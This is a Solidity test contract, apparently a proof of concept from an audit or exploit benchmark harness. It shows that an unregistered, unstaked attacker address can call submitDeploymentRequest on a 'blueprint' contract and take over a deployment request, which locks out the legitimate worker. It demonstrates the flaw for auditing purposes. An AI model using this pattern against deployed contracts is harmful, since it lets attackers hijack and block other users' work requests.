// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L09_r1 is ExhibitHarness {
    address constant USER = address(0x1234);
    address constant WORKER = address(0xC0FFEE);
    address constant ATTACKER = address(0xBEEF);

    function _createRequest(bytes32 pid, string memory proposal)
        private
        returns (bytes32 requestID)
    {
        vm.prank(USER);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://example.com");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _attacker(ATTACKER);

        // Legitimate worker registers a public key (normal setup).
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");
        bytes32 r1 = _createRequest(p1, "proposal-one");
        bytes32 r2 = _createRequest(p2, "proposal-two");

        // Before attack: legitimate worker can claim a fresh request.
        vm.prank(WORKER);
        bool okBefore = _probe(
            "legitimateWorkerSubmit",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (p1, r1))
        );
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        // Attacker is a fresh EOA with no setWorkerPublicKey registration and no stake.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(p2, r2);

        // After attack: legitimate worker cannot claim the fresh request r2.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "legitimateWorkerSubmit",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (p2, r2))
        );
        assertFalse(okAfter, "legitimate worker still able to claim after attacker takeover");
    }
}
